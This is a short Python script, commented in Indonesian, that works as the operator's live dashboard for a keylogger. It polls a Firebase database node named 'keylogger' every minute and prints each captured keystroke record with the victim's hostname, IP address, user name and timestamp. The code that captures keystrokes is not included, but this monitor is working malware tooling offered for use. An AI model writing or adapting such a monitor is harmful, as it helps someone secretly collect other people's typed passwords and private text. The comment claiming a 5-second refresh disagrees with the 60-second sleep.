import firebase_admin
from firebase_admin import credentials, db
from tabulate import tabulate
import time
import os

def shorten(text, max_len=50):
    """Potong teks panjang dan rapikan spasi"""
    if not text:
        return ""
    cleaned = " ".join(text.split())
    return cleaned if len(cleaned) <= max_len else cleaned[:max_len] + "..."

# Load file kredensial dari Firebase (hanya sekali di awal)
cred = credentials.Certificate("credentials.json")
firebase_admin.initialize_app(cred, {
    'databaseURL': 'https://datakey-162f4-default-rtdb.asia-southeast1.firebasedatabase.app'
})

# Jalankan loop untuk live monitor
while True:
    os.system("cls" if os.name == "nt" else "clear")  # Bersihkan layar terminal
    ref = db.reference('keylogger')
    data = ref.get()

    if data:
        table = []
        for key_id, info in sorted(data.items(), key=lambda x: x[1].get('timestamp', '')):
            table.append([
                key_id,
                info.get('hostname', ''),
                info.get('ip', ''),
                shorten(info.get('key', '')),
                info.get('timestamp', ''),
                info.get('user', '')
            ])

        headers = ["ID", "Hostname", "IP", "Key", "Timestamp", "User"]
        print(tabulate(table, headers=headers, tablefmt="grid"))
    else:
        print("Tidak ada data ditemukan.")

    time.sleep(60)  # refresh setiap 5 detik
